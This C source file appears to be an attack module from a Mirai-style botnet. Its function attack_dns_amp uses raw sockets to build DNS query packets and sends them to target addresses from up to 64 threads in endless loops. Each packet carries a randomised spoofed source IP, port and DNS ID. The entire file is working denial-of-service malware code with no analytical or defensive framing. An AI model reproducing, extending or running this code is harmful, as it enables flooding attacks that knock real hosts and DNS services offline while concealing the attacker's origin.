#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <linux/ip.h>
#include <linux/udp.h>
#include <string.h>
#include <errno.h>
#include <pthread.h>

#include "includes.h"
#include "attack.h"
#include "checksum.h"
#include "rand.h"
#include "protocol.h"
#include "table.h"

#define DNS_MAX_THREADS 64
#define DNS_QTYPE_A     1
#define DNS_QCLASS_IN   1

struct dns_thread_data {
    int fd;
    struct sockaddr_in target;
    char *pkt;
    int pkt_len;
    uint16_t dns_id;
};

static int dns_encode_name(char *output, const char *domain)
{
    int i = 0, j = 0;
    char *dot;

    while (*domain)
    {
        dot = strchr(domain, '.');
        if (!dot) dot = (char *)(domain + strlen(domain));

        int len = dot - domain;
        output[i++] = len;
        memcpy(&output[i], domain, len);
        i += len;

        if (*dot == 0) break;
        domain = dot + 1;
    }
    output[i++] = 0;
    return i;
}

static void *dns_send_thread(void *arg)
{
    struct dns_thread_data *data = (struct dns_thread_data *)arg;

    while (TRUE)
    {
        char pkt_copy[512];
        memcpy(pkt_copy, data->pkt, data->pkt_len);

        struct iphdr *iph = (struct iphdr *)pkt_copy;
        struct udphdr *udph = (struct udphdr *)(iph + 1);
        struct dnshdr *dnsh = (struct dnshdr *)(udph + 1);

        /* Randomize source IP and port */
        iph->saddr = rand_next();
        iph->id = rand_next() & 0xffff;
        iph->check = 0;
        iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

        udph->source = rand_next() & 0xffff;

        /* Randomize DNS ID */
        dnsh->id = rand_next() & 0xffff;

        /* Recalculate UDP checksum */
        udph->check = 0;
        udph->check = checksum_tcpudp(iph, udph, udph->len, ntohs(udph->len));

        sendto(data->fd, pkt_copy, data->pkt_len, MSG_NOSIGNAL,
               (struct sockaddr *)&data->target, sizeof(struct sockaddr_in));
    }

    return NULL;
}

void attack_dns_amp(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    char *domain = attack_get_opt_str(opts_len, opts, ATK_OPT_DOMAIN, "google.com");
    uint16_t dns_id = attack_get_opt_int(opts_len, opts, ATK_OPT_DNS_HDR_ID, 0xffff);
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    int num_threads = attack_get_opt_int(opts_len, opts, ATK_OPT_THREADS, DNS_MAX_THREADS);

    if (num_threads > DNS_MAX_THREADS) num_threads = DNS_MAX_THREADS;
    if (num_threads <= 0) num_threads = 1;

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_UDP)) == -1)
    {
#ifdef DEBUG
        printf("[dns] Failed to create raw socket\n");
#endif
        while (1) sleep(1);
        return;
    }

    i = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &i, sizeof(int)) == -1)
    {
#ifdef DEBUG
        printf("[dns] Failed to set IP_HDRINCL\n");
#endif
        close(fd);
        while (1) sleep(1);
        return;
    }

    for (i = 0; i < targs_len; i++)
    {
        char dns_name[256];
        int name_len = dns_encode_name(dns_name, domain);

        int dns_payload_len = sizeof(struct dnshdr) + name_len + sizeof(struct dns_question);
        int total_len = sizeof(struct iphdr) + sizeof(struct udphdr) + dns_payload_len;

        char *pkt = calloc(total_len, sizeof(char));
        struct iphdr *iph = (struct iphdr *)pkt;
        struct udphdr *udph = (struct udphdr *)(iph + 1);
        struct dnshdr *dnsh = (struct dnshdr *)(udph + 1);
        char *qname = (char *)(dnsh + 1);
        struct dns_question *dq = (struct dns_question *)(qname + name_len);

        /* IP header */
        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->tot_len = htons(total_len);
        iph->ttl = ip_ttl;
        iph->protocol = IPPROTO_UDP;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;

        /* UDP header */
        udph->source = htons(53);
        udph->dest = htons(53);
        udph->len = htons(sizeof(struct udphdr) + dns_payload_len);

        /* DNS header */
        dnsh->id = (dns_id == 0xffff) ? (rand_next() & 0xffff) : dns_id;
        dnsh->opts = htons(0x0100); /* Recursion desired */
        dnsh->qdcount = htons(1);
        dnsh->ancount = 0;
        dnsh->nscount = 0;
        dnsh->arcount = 0;

        /* DNS query name */
        memcpy(qname, dns_name, name_len);

        /* DNS query type and class */
        dq->qtype = htons(DNS_QTYPE_A);
        dq->qclass = htons(DNS_QCLASS_IN);

        /* Calculate checksums */
        iph->check = 0;
        iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

        udph->check = 0;
        udph->check = checksum_tcpudp(iph, udph, udph->len, ntohs(udph->len));

        /* Launch threads */
        pthread_t threads[DNS_MAX_THREADS];
        struct dns_thread_data thread_data;

        thread_data.fd = fd;
        thread_data.target = targs[i].sock_addr;
        thread_data.pkt = pkt;
        thread_data.pkt_len = total_len;
        thread_data.dns_id = dns_id;

        int t;
        for (t = 0; t < num_threads; t++)
        {
            pthread_create(&threads[t], NULL, dns_send_thread, &thread_data);
        }

        for (t = 0; t < num_threads; t++)
        {
            pthread_join(threads[t], NULL);
        }

        free(pkt);
    }

    close(fd);
}
